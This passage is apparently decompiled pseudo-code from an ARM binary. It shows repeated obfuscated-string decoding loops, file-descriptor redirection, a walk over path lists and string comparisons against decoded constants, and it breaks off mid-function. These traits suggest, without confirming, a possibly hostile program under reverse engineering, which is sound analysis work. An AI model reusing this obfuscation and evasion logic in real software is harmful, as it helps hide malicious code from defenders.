    FUN_00021b8c(*(undefined4 *)(iVar6 + 0x279b4),local_205c);
    iVar6 = DAT_00024048;
    uVar9 = 0xfffffff9;
    iVar10 = DAT_00024048 + 0x279f4;
    do {
      uVar7 = uVar9;
      if (2 < uVar9) {
        uVar7 = uVar9 - 9;
      }
      if ((((2 < uVar7) && (pcVar3 = *(char **)(iVar10 + uVar9 * 4), pcVar3 != (char *)0x0)) &&
          (*pcVar3 != '\0')) &&
         (*(char *)(iVar6 + 0x23858) != '\0' || *(char *)(iVar6 + 0x24858) != '\0')) {
        FUN_00020df0();
      }
      uVar9 = uVar9 + 1;
    } while (uVar9 != 0xe);
  }
  local_2020 = DAT_00024050;
  iStack_2018 = DAT_00024050 + -0x210f5c3;
  uStack_201c = DAT_00024054;
  local_2014 = 0x6c;
  if (*(char *)(DAT_0002404c + 0x238b8) != '\0' || *(char *)(DAT_0002404c + 0x248b8) != '\0') {
    FUN_00020df0(&local_2020);
  }
  FUN_00021f68();
  iVar6 = DAT_0002405c;
  if (*(int *)(DAT_00024058 + 0x23900) == 0) {
    bVar1 = *(byte *)(DAT_000240a4 + 0x24c90);
    bVar2 = bVar1 | *(byte *)(DAT_000240a4 + 0x23c90);
  }
  else {
    iVar11 = DAT_0002405c + 0x269dc;
    FUN_00020ce8(0,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(2,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(3,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(4,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(5,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(6,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(7,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(8,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(9,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(10,aiStack_1020);
    FUN_00021b8c(aiStack_1020,iVar11);
    FUN_00020ce8(0xb,aiStack_1020);
    iVar10 = DAT_00024060;
    FUN_00021b8c(aiStack_1020,iVar11);
    iVar11 = iVar6 + 0x2591c;
    FUN_0004a214(aiStack_1020,0x1000,DAT_00024064 + 0x23a48,*(undefined4 *)(iVar10 + 0x23a40),iVar11
                );
    FUN_00021b8c(aiStack_1020,0);
    FUN_0004a214(aiStack_1020,0x1000,DAT_00024068 + 0x23a70,*(undefined4 *)(iVar10 + 0x23a6c),iVar11
                );
    FUN_00021b8c(aiStack_1020,0);
    FUN_0004a214(aiStack_1020,0x1000,DAT_0002406c + 0x23a98,*(undefined4 *)(iVar10 + 0x23a70),iVar11
                );
    FUN_00021b8c(aiStack_1020,0);
    if (((*(char **)(iVar10 + 0x23a74) != (char *)0x0) && (**(char **)(iVar10 + 0x23a74) != '\0'))
       && (*(char *)(iVar6 + 0x2391c) != '\0' || *(char *)(iVar6 + 0x2491c) != '\0')) {
      FUN_00020df0();
    }
    if (((*(char **)(DAT_00024070 + 0x23b28) != (char *)0x0) &&
        (**(char **)(DAT_00024070 + 0x23b28) != '\0')) &&
       (*(char *)(DAT_00024074 + 0x23b10) != '\0' || *(char *)(DAT_00024074 + 0x24b10) != '\0')) {
      FUN_00020df0();
    }
    if (((*(char **)(DAT_00024078 + 0x23b6c) != (char *)0x0) &&
        (**(char **)(DAT_00024078 + 0x23b6c) != '\0')) &&
       (*(char *)(DAT_0002407c + 0x23b50) != '\0' || *(char *)(DAT_0002407c + 0x24b50) != '\0')) {
      FUN_00020df0();
    }
    if (((*(char **)(DAT_00024080 + 0x23bb0) != (char *)0x0) &&
        (**(char **)(DAT_00024080 + 0x23bb0) != '\0')) &&
       (*(char *)(DAT_00024084 + 0x23b90) != '\0' || *(char *)(DAT_00024084 + 0x24b90) != '\0')) {
      FUN_00020df0();
    }
    if (((*(char **)(DAT_00024088 + 0x23bf4) != (char *)0x0) &&
        (**(char **)(DAT_00024088 + 0x23bf4) != '\0')) &&
       (*(char *)(DAT_0002408c + 0x23bd0) != '\0' || *(char *)(DAT_0002408c + 0x24bd0) != '\0')) {
      FUN_00020df0();
    }
    if (((*(char **)(DAT_00024090 + 0x23c38) != (char *)0x0) &&
        (**(char **)(DAT_00024090 + 0x23c38) != '\0')) &&
       (*(char *)(DAT_00024094 + 0x23c10) != '\0' || *(char *)(DAT_00024094 + 0x24c10) != '\0')) {
      FUN_00020df0();
    }
    iVar10 = DAT_0002409c;
    iVar6 = DAT_00024098;
    iVar11 = DAT_00024098 + 0x26cf4;
    FUN_00021b8c(*(undefined4 *)(DAT_0002409c + 0x23c88),iVar11);
    FUN_00021b8c(*(undefined4 *)(iVar10 + 0x23c8c),iVar11);
    if (*(char *)(iVar6 + 0x23c34) == '\0' && *(char *)(iVar6 + 0x24c34) == '\0') goto LAB_00023eec;
    FUN_00020df0(DAT_000240a0 + 0x23c70);
    bVar1 = *(byte *)(iVar6 + 0x24c34);
    bVar2 = bVar1 | *(byte *)(iVar6 + 0x23c34);
  }
  if (bVar2 != 0) {
    pbVar4 = (byte *)(DAT_000240a8 + 0x23caf);
    pcVar3 = &cStack_2045;
    uVar9 = DAT_000240ac;
    do {
      uVar7 = DAT_000240b0 * (uVar9 + DAT_000240b4 + (uVar9 + DAT_000240b4 >> 0xd));
      pbVar4 = pbVar4 + 1;
      uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
      uVar12 = DAT_000240b0 * (uVar9 + (uVar9 >> 0xd));
      uVar9 = uVar9 + DAT_000240b8;
      pcVar3 = pcVar3 + 1;
      *pcVar3 = (*pbVar4 << (8 - uVar7 & 0xff) | *pbVar4 >> uVar7) -
                ((char)uVar12 + (char)(uVar12 >> 0x11));
    } while (uVar9 != DAT_000240bc);
    pbVar4 = (byte *)(DAT_000240c0 + 0x23d1b);
    pcVar3 = (char *)((int)&local_205c + 3);
    local_2021 = 0;
    uVar9 = DAT_000240c4;
    do {
      uVar7 = DAT_000240b0 * (uVar9 + DAT_000240b4 + (uVar9 + DAT_000240b4 >> 0xd));
      pbVar4 = pbVar4 + 1;
      uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
      uVar12 = DAT_000240b0 * (uVar9 + (uVar9 >> 0xd));
      uVar9 = uVar9 + DAT_000240b8;
      pcVar3 = pcVar3 + 1;
      *pcVar3 = (*pbVar4 << (8 - uVar7 & 0xff) | *pbVar4 >> uVar7) -
                ((char)uVar12 + (char)(uVar12 >> 0x11));
    } while (uVar9 != DAT_000240c8);
    local_2047 = 0;
    iVar6 = FUN_0004b000(local_2044);
    iVar10 = FUN_0004b000(local_2058);
    pcVar3 = local_2058 + iVar10 + 1;
    iVar10 = FUN_0004b000(pcVar3);
    FUN_00044034(0,local_2058,0,0x20,0);
    FUN_00044034(0,pcVar3,0,DAT_000240cc,0);
    FUN_00044034(0,pcVar3 + iVar10 + 1,0,0x20,0);
    if (*(char *)(DAT_000240d0 + 0x25e18) != '\0') {
      iVar11 = FUN_0004a214(aiStack_1020,0x1000,*(undefined4 *)(DAT_000240f8 + 0x23ffc),local_2058,
                            DAT_000240d0 + 0x25e18);
      if (iVar11 - 1U <= DAT_000240fc) {
        FUN_0004db00(aiStack_1020);
      }
    }
    if ((local_2044[iVar6 + 1] != '\0') &&
       (*(char *)(DAT_000240d4 + 0x23e3c) != '\0' || *(char *)(DAT_000240d4 + 0x24e3c) != '\0')) {
      FUN_00020df0(local_2044 + iVar6 + 1);
    }
    FUN_0004daf0();
    FUN_00044034(0,local_2058,0,0x21,0);
    iVar6 = DAT_000240dc;
    FUN_00044034(0,pcVar3,0,DAT_000240d8,0);
    FUN_00044034(0,pcVar3 + iVar10 + 1,0,0x21,0);
    if (*(char *)(iVar6 + 0x23e9c) != '\0') {
      FUN_0004db00(iVar6 + 0x23e9c);
    }
    bVar1 = *(byte *)(iVar6 + 0x24e9c);
  }
  if (bVar1 != 0) {
    iVar10 = DAT_000240e0 + 0x24ed8;
    iVar6 = FUN_0004aee4(iVar10,DAT_000240e0 + 0x23ed8);
    if (iVar6 != 0) {
      FUN_0004db00(iVar10);
    }
  }
LAB_00023eec:
  FUN_0004daf0();
  return;
}

// ---------------------------------------------------------
// Function: FUN_00024100 @ 00024100
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_00024100(byte *param_1)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  undefined4 uVar9;
  undefined4 **ppuVar10;
  int *piVar11;
  uint uVar12;
  undefined4 uVar13;
  undefined4 *extraout_r2;
  char cVar14;
  char *pcVar15;
  uint uVar16;
  undefined4 uVar17;
  int extraout_r3;
  undefined4 *puVar18;
  uint uVar19;
  undefined4 **ppuVar20;
  int *piVar22;
  undefined4 *puVar23;
  int iVar24;
  uint uVar25;
  undefined1 *puVar26;
  byte *pbVar27;
  char *pcVar28;
  uint uVar29;
  bool bVar30;
  char *local_23a0;
  undefined2 *local_2398;
  uint local_2390;
  undefined4 *local_2378;
  undefined4 *local_2374;
  int local_2370;
  undefined1 local_236c;
  undefined4 *local_2368;
  undefined4 *local_2364;
  int local_2360;
  undefined2 local_235c;
  undefined1 local_235a;
  char local_2358 [32];
  char local_2338 [5];
  undefined1 local_2333;
  undefined2 local_2310;
  undefined1 local_230e;
  undefined1 auStack_230d [60];
  undefined1 local_22d1;
  undefined4 *local_22d0;
  int local_22cc;
  int local_22c8;
  int local_22c4;
  int local_22c0;
  int local_22bc;
  int local_22b8;
  int local_22b4;
  int local_22b0;
  int local_22ac;
  int local_22a8;
  int local_22a4;
  int local_22a0;
  int local_229c;
  int local_2298;
  undefined4 local_2294;
  undefined4 *local_2290;
  int local_228c;
  int local_2288;
  undefined2 local_2284;
  undefined1 local_2282;
  undefined1 local_2251;
  char local_2230 [14];
  undefined1 local_2222;
  char local_21d0 [95];
  char cStack_2171;
  undefined4 local_2170;
  undefined4 local_216c;
  undefined1 auStack_2168 [88];
  int local_2110;
  int local_210c;
  undefined1 local_20f3;
  undefined4 local_20d8;
  int local_20d4;
  int local_20d0;
  undefined2 local_20cc;
  undefined1 local_20ca;
  uint local_20c8;
  int local_2078;
  int local_2074;
  char local_2040 [4096];
  undefined4 *local_1040;
  int iStack_103c;
  undefined1 local_1037;
  uint local_1030;
  int local_1024;
  int local_1010;
  uint local_100c;
  int local_fe0;
  int local_fdc;
  undefined4 **ppuVar21;
  
  if (*(int *)(DAT_00024f9c + 0x24110) != 0) {
    return;
  }
  piVar11 = (int *)(DAT_00024fa0 + 0x24148);
  iVar2 = *piVar11;
  *(int *)(DAT_00024f9c + 0x24110) = 1;
  iVar3 = DAT_00024fa8;
  if (iVar2 == 0) {
    pcVar15 = (char *)(DAT_00024fa4 + 0x24167);
    *piVar11 = 1;
    iVar5 = DAT_00025144;
    iVar4 = DAT_00025140;
    iVar2 = DAT_0002513c;
    uVar16 = DAT_00024fb0;
    pbVar27 = (byte *)(iVar3 + 0x2416b);
    uVar8 = DAT_00024fac;
    pcVar28 = pcVar15;
    do {
      uVar12 = iVar5 * (uVar8 + iVar4 + (uVar8 + iVar4 >> 0xd));
      pbVar27 = pbVar27 + 1;
      uVar12 = uVar12 + (uVar12 >> 0x11) & 7;
      uVar25 = iVar5 * (uVar8 + (uVar8 >> 0xd));
      uVar8 = uVar8 + iVar2;
      pcVar28 = pcVar28 + 1;
      *pcVar28 = (*pbVar27 << (8 - uVar12 & 0xff) | *pbVar27 >> uVar12) -
                 ((char)uVar25 + (char)(uVar25 >> 0x11));
      iVar3 = DAT_00024fb4;
    } while (uVar8 != uVar16);
    *(undefined1 *)(DAT_00024fb4 + 0x242c1) = 0;
    iVar4 = DAT_00024ffc;
    iVar2 = 0;
    do {
      pcVar15 = pcVar15 + 1;
      if (*pcVar15 == '\0') {
        iVar2 = iVar2 + 1;
      }
    } while ((char *)(iVar3 + 0x242c0) != pcVar15);
    if (iVar2 == 0xf) {
      iVar2 = DAT_00024ff8 + 0x2446c;
      *(int *)(DAT_00024ffc + 0x24470) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24474) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24478) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x2447c) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24480) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24484) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24488) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x2448c) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24490) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24494) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x24498) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x2449c) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x244a0) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      iVar2 = iVar2 + iVar3 + 1;
      *(int *)(iVar4 + 0x244a4) = iVar2;
      iVar3 = FUN_0004b000(iVar2);
      *(undefined4 *)(DAT_00025000 + 0x2458c) = 1;
      *(int *)(iVar4 + 0x244a8) = iVar2 + iVar3 + 1;
    }
  }
  iVar3 = DAT_00024fbc + 0x2421c;
  iVar2 = DAT_00024fc0 + 0x24220;
  piVar11 = (int *)(DAT_00024fb8 + 0x2421c);
  do {
    while (iVar3 = FUN_00043e78(iVar3,1), iVar3 < 0) {
      iVar3 = *piVar11;
      piVar11 = piVar11 + 1;
      if (iVar3 == 0) goto LAB_00024250;
    }
    FUN_0004db68(iVar3,iVar2,2);
    FUN_0004d814(iVar3);
    iVar3 = *piVar11;
    piVar11 = piVar11 + 1;
  } while (iVar3 != 0);
LAB_00024250:
  uVar13 = DAT_00024fd4;
  uVar9 = DAT_00024fd0;
  piVar11 = (int *)(DAT_00024fc4 + 0x24270);
  iVar3 = DAT_00024fc8 + 0x24274;
  iVar2 = DAT_00024fcc + 0x2427c;
  do {
    iVar4 = FUN_00049844(iVar3,&local_1040);
    if (((iVar4 == 0) && ((local_1030 & 0xf000) != 0x4000)) &&
       (((local_1030 & 0xf000) != 0x8000 ||
        (local_100c != (local_1010 == 0) ||
         local_100c - (local_1010 == 0) < (uint)(0x1f < local_1010 - 1U))))) {
      FUN_0004db00(iVar3);
      iVar4 = FUN_00043e78(iVar3,uVar13,uVar9);
      if (-1 < iVar4) {
        FUN_0004db68(iVar4,iVar2,0x11);
        FUN_0004d814(iVar4);
        FUN_000493bc(iVar3,uVar9);
      }
    }
    piVar11 = piVar11 + 1;
    iVar3 = *piVar11;
  } while (iVar3 != 0);
  piVar11 = (int *)(DAT_00024fd8 + 0x24318);
  if ((*piVar11 < 0) && (piVar22 = (int *)(DAT_00024fdc + 0x2432c), *piVar22 == 0)) {
    iVar3 = FUN_0002072c();
    if (iVar3 < 2) {
      iVar3 = FUN_00043e78(DAT_00024fe8 + 0x24428,DAT_00024fec);
      *piVar11 = iVar3;
      if (-1 < iVar3) {
        local_1040 = (undefined4 *)0x1e;
        FUN_000460c0(iVar3,DAT_00024ff0,&local_1040);
        FUN_000460c0(*piVar11,DAT_00024ff4,0);
      }
    }
    else {
      *piVar22 = 1;
    }
  }
  iVar3 = FUN_0004c0b8(&local_1040,0,DAT_00024fe0 + 0x24344);
  if (iVar3 == 0) {
    FUN_0004c668(local_1040);
  }
  iVar2 = DAT_0002500c;
  iVar3 = DAT_00025008;
  if (*(int *)(DAT_00024fe4 + 0x24360) == 0) {
    return;
  }
  if ((param_1 == (byte *)0x0) || (uVar16 = (uint)*param_1, uVar16 == 0)) {
LAB_000245ac:
    local_2310 = (undefined2)DAT_00025004;
    local_230e = 0x6e;
    puVar26 = auStack_230d;
  }
  else {
    iVar5 = 1;
    iVar4 = 0;
    do {
      if (uVar16 < 0x5b) {
        if (((0x40 < uVar16) || (uVar16 == 0x2d)) || (uVar16 - 0x30 < 10)) goto LAB_000243b4;
      }
      else if ((uVar16 == 0x5f) || (uVar16 - 0x61 < 0x1a)) {
LAB_000243b4:
        *(char *)((int)&local_2310 + iVar4) = (char)uVar16;
        iVar4 = iVar5;
      }
      param_1 = param_1 + 1;
      uVar16 = (uint)*param_1;
      if (uVar16 == 0) {
        if (iVar4 == 0) goto LAB_000245ac;
        puVar26 = (undefined1 *)((int)&local_2310 + iVar4);
        goto LAB_000245cc;
      }
      iVar5 = iVar4 + 1;
    } while (iVar4 != 0x3f);
    puVar26 = &local_22d1;
  }
LAB_000245cc:
  local_2398 = &local_2310;
  *puVar26 = 0;
  FUN_0004a214(iVar3 + 0x265e0,0x40,iVar2 + 0x245f0,local_2398);
  iVar5 = DAT_00025144;
  iVar4 = DAT_00025140;
  iVar2 = DAT_0002513c;
  uVar16 = DAT_00025018;
  pcVar28 = (char *)((int)&DAT_000287b0 + iVar3 + 3);
  pbVar27 = (byte *)(DAT_00025010 + 0x2460b);
  uVar8 = DAT_00025014;
  do {
    uVar12 = iVar5 * (uVar8 + iVar4 + (uVar8 + iVar4 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar25 = uVar12 + (uVar12 >> 0x11) & 7;
    uVar12 = iVar5 * (uVar8 + (uVar8 >> 0xd));
    uVar8 = uVar8 + iVar2;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar25 & 0xff) | *pbVar27 >> uVar25) -
               ((char)uVar12 + (char)(uVar12 >> 0x11));
  } while (uVar8 != uVar16);
  piVar22 = (int *)((int)&DAT_000287fc + DAT_0002501c);
  piVar11 = (int *)(DAT_0002501c + 0x28850);
  iVar3 = DAT_0002501c + 0x28854;
  *(undefined1 *)(DAT_0002501c + 0x289b4) = 0;
  do {
    piVar22 = piVar22 + 1;
    *piVar22 = iVar3;
    iVar2 = FUN_0004b000(iVar3);
    iVar3 = iVar3 + iVar2 + 1;
  } while (piVar11 != piVar22);
  local_2040[0] = '\0';
  local_235a = 0;
  local_2368 = DAT_000250b4;
  local_2364 = DAT_000250b4 + -0x27fd033;
  local_2360 = (int)DAT_000250b4 + -0xa4309c3;
  pbVar27 = (byte *)(DAT_00025020 + 0x246ef);
  pcVar28 = &cStack_2171;
  local_235c = (undefined2)DAT_0002502c;
  uVar16 = DAT_00025024;
  do {
    uVar8 = DAT_00025144 * (uVar16 + DAT_00025140 + (uVar16 + DAT_00025140 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar12 = uVar8 + (uVar8 >> 0x11) & 7;
    uVar8 = DAT_00025144 * (uVar16 + (uVar16 >> 0xd));
    uVar16 = uVar16 + DAT_0002513c;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar12 & 0xff) | *pbVar27 >> uVar12) -
               ((char)uVar8 + (char)(uVar8 >> 0x11));
  } while (uVar16 != DAT_00025028);
  local_20f3 = 0;
  local_22d0 = &local_2170;
  iVar3 = FUN_0004b000(&local_2170);
  iVar2 = (int)&local_2170 + iVar3 + 1;
  local_22cc = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22c8 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22c4 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22c0 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22bc = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22b8 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22b4 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22b0 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22ac = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22a8 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22a4 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_22a0 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_229c = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  iVar2 = iVar2 + iVar3 + 1;
  local_2298 = iVar2;
  iVar3 = FUN_0004b000(iVar2);
  local_2294 = iVar2 + iVar3 + 1;
  iVar3 = FUN_0004d9cc(&local_2368,&local_1040,DAT_000250c8);
  if (0 < iVar3) {
    ppuVar10 = &local_22d0;
    iVar2 = DAT_00025030 + 0x248d4;
    *(char *)((int)&local_1040 + iVar3) = '\0';
    pcVar28 = (char *)(DAT_00025034 + 0x248e4);
    ppuVar20 = ppuVar10;
LAB_00024910:
    ppuVar21 = ppuVar20 + 1;
    puVar23 = *ppuVar20;
    iVar3 = FUN_0004986c(puVar23,&local_20d8);
    if (((iVar3 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
       (iVar3 = FUN_000208cc(puVar23), iVar3 != 0)) {
      local_2378 = DAT_000250b4;
      local_2374 = DAT_000250b4 + -0x15033;
      local_2370 = (int)DAT_000250b4 + 0x401fe46;
      local_2358[0] = '\0';
      local_236c = 0;
      iVar3 = FUN_00043e78(&local_2378,0);
      if (-1 < iVar3) {
        iVar24 = DAT_00025038 + 0x24998;
        iVar4 = 0;
        iVar5 = DAT_000250c8;
LAB_00024994:
        do {
          puVar26 = (undefined1 *)(iVar4 + iVar24);
          iVar6 = FUN_0004d998(iVar3,puVar26,iVar5);
          if (-1 < iVar6) {
            if (iVar6 == 0) {
              FUN_0004d814(iVar3);
              *puVar26 = 0;
              if (iVar4 < 1) goto LAB_0002524c;
            }
            else {
              iVar4 = iVar4 + iVar6;
              if (iVar4 <= DAT_000250cc) {
                iVar5 = 0xfff - iVar4;
                goto LAB_00024994;
              }
              FUN_0004d814(iVar3);
              *(undefined1 *)(iVar4 + iVar24) = 0;
            }
            if (*pcVar28 == '\0') goto LAB_0002524c;
            iVar3 = DAT_00025094 + 0x24f50;
            iVar4 = DAT_00025098 + 0x24f60;
            local_2390 = 0;
            iVar5 = DAT_0002509c + 0x24f74;
            pcVar15 = pcVar28;
            goto LAB_00025194;
          }
          piVar11 = (int *)FUN_00043ca4();
        } while (*piVar11 == 4);
        FUN_0004d814(iVar3);
      }
      goto LAB_0002524c;
    }
    goto LAB_00024904;
  }
LAB_00024ba0:
  iVar3 = DAT_000250d0;
  if (local_2040[0] != '\0') {
    puVar23 = (undefined4 *)(DAT_000250d0 + 0x254d4);
    iVar5 = DAT_000250d0 + 0x254d8;
    iVar4 = DAT_000250d4 + 0x254dc;
    FUN_0004a214(iVar5,0x1000,iVar4,local_2040);
    iVar2 = DAT_000250d8;
    FUN_0004a214(iVar3 + 0x264d8,0x1000,iVar4,local_2040);
    FUN_0004a214(iVar3 + 0x27518,0x1080,*(undefined4 *)(iVar2 + 0x25528),iVar5,iVar3 + 0x274d8);
    FUN_0004a214(iVar3 + 0x28598,0x10c0,*(undefined4 *)(iVar2 + 0x25530),iVar3 + 0x27518);
    *puVar23 = 1;
    if ((*(int *)(DAT_000250dc + 0x25560) != 0) && (*(char *)(iVar3 + 0x254d8) != '\0')) {
      FUN_00022878();
    }
    iVar3 = FUN_0004986c(DAT_000250e0 + 0x25588,&local_1040);
    if (((iVar3 != 0) || ((local_1030 & 0xf000) != 0x8000)) ||
       (((local_1030 & 0x49) == 0 || ((int)local_100c < (int)(uint)(local_1010 == 0))))) {
      puVar23 = (undefined4 *)(DAT_000250e4 + 0x255d4);
      *(undefined1 *)(DAT_000250e4 + 0x255d8) = 0;
      *puVar23 = 0;
    }
  }
  goto LAB_00024bac;
LAB_00025194:
  do {
    puVar26 = (undefined1 *)FUN_0004adec(pcVar15,10);
    if (puVar26 == (undefined1 *)0x0) {
      local_2290 = (undefined4 *)((uint)local_2290._1_3_ << 8);
      local_2230[0] = '\0';
      local_2338[0] = '\0';
      local_21d0[0] = '\0';
      iVar24 = FUN_0004a23c(pcVar15,iVar3,&local_2290,local_2230,local_2338,local_21d0);
      if ((iVar24 != 4) || (local_2338[0] == '\0')) break;
      uVar16 = FUN_0004b000(local_2230);
      uVar8 = FUN_0004b000(puVar23);
      if (uVar8 < uVar16) break;
      iVar24 = FUN_0004b098(puVar23,local_2230,uVar16);
      bVar30 = uVar16 == local_2390;
      if (local_2390 <= uVar16) {
        bVar30 = iVar24 == 0;
      }
      if (!bVar30) break;
LAB_00025224:
      FUN_0004a214(local_2358,0x20,iVar4,local_2338);
      local_2390 = uVar16;
      if (puVar26 == (undefined1 *)0x0) break;
    }
    else {
      *puVar26 = 0;
      local_2290 = (undefined4 *)((uint)local_2290._1_3_ << 8);
      local_2230[0] = '\0';
      local_2338[0] = '\0';
      local_21d0[0] = '\0';
      iVar24 = FUN_0004a23c(pcVar15,iVar5,&local_2290,local_2230,local_2338,local_21d0);
      if ((iVar24 == 4) && (local_2338[0] != '\0')) {
        uVar16 = FUN_0004b000(local_2230);
        uVar8 = FUN_0004b000(puVar23);
        if (uVar16 <= uVar8) {
          iVar24 = FUN_0004b098(puVar23,local_2230,uVar16);
          bVar30 = local_2390 == uVar16;
          if (local_2390 <= uVar16) {
            bVar30 = iVar24 == 0;
          }
          if (bVar30) goto LAB_00025224;
        }
      }
    }
    pcVar15 = puVar26 + 1;
  } while (puVar26[1] != '\0');
LAB_0002524c:
  local_23a0 = local_2358;
  iVar3 = FUN_0004aee4(local_23a0,iVar2);
  if (((((iVar3 != 0) && (iVar3 = FUN_0004aee4(local_23a0,DAT_000250a0 + 0x25270), iVar3 != 0)) &&
       (iVar3 = FUN_0004aee4(local_23a0,DAT_000250a4 + 0x2528c), iVar3 != 0)) &&
      ((iVar3 = FUN_0004aee4(local_23a0,DAT_000250a8 + 0x252a4), iVar3 != 0 &&
       (iVar3 = FUN_0004aee4(local_23a0,DAT_000250ac + 0x252bc), iVar3 != 0)))) &&
     ((iVar3 = FUN_0004aee4(local_23a0,DAT_000250b0 + 0x252d4), iVar3 != 0 &&
      (iVar3 = FUN_000215f4(puVar23,local_2398,&local_1040,local_2040), iVar3 != 0))))
  goto LAB_00024ba0;
LAB_00024904:
  ppuVar20 = ppuVar21;
  if (ppuVar21 == &local_2290) goto LAB_00025358;
  goto LAB_00024910;
LAB_00025358:
  local_2378 = DAT_000250b4;
  local_2374 = DAT_000250b4 + -0x15033;
  local_2370 = (int)DAT_000250b4 + 0x401fe46;
  pbVar27 = (byte *)(DAT_000250b8 + 0x25387);
  pcVar28 = (char *)((int)&local_2294 + 3);
  local_236c = 0;
  uVar16 = DAT_000250bc;
  do {
    uVar8 = DAT_00025144 * (uVar16 + DAT_00025140 + (uVar16 + DAT_00025140 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar12 = uVar8 + (uVar8 >> 0x11) & 7;
    uVar8 = DAT_00025144 * (uVar16 + (uVar16 >> 0xd));
    uVar16 = uVar16 + DAT_0002513c;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar12 & 0xff) | *pbVar27 >> uVar12) -
               ((char)uVar8 + (char)(uVar8 >> 0x11));
  } while (uVar16 != DAT_000250c0);
  iVar2 = 0;
  local_2251 = 0;
  iVar3 = FUN_00043e78(&local_2378,0);
  if (-1 < iVar3) {
    iVar5 = DAT_000250c4 + 0x25428;
    iVar4 = DAT_000250c8;
LAB_00025424:
    do {
      puVar26 = (undefined1 *)(iVar2 + iVar5);
      iVar24 = FUN_0004d998(iVar3,puVar26,iVar4);
      if (-1 < iVar24) {
        if (iVar24 == 0) {
          FUN_0004d814(iVar3);
          *puVar26 = 0;
          if (iVar2 < 1) goto LAB_0002565c;
        }
        else {
          iVar2 = iVar2 + iVar24;
          if (iVar2 <= DAT_000250cc) {
            iVar4 = 0xfff - iVar2;
            goto LAB_00025424;
          }
          FUN_0004d814(iVar3);
          *(undefined1 *)(iVar2 + iVar5) = 0;
        }
        pcVar28 = (char *)(DAT_0002503c + 0x24a14);
        if (*pcVar28 == '\0') goto LAB_0002565c;
        iVar3 = DAT_00025040 + 0x24a2c;
        iVar5 = 0;
        iVar2 = DAT_00025044 + 0x24a3c;
        iVar4 = DAT_00025048 + 0x24a4c;
        goto LAB_00024ab4;
      }
      piVar11 = (int *)FUN_00043ca4();
    } while (*piVar11 == 4);
    FUN_0004d814(iVar3);
  }
  goto LAB_0002565c;
  while( true ) {
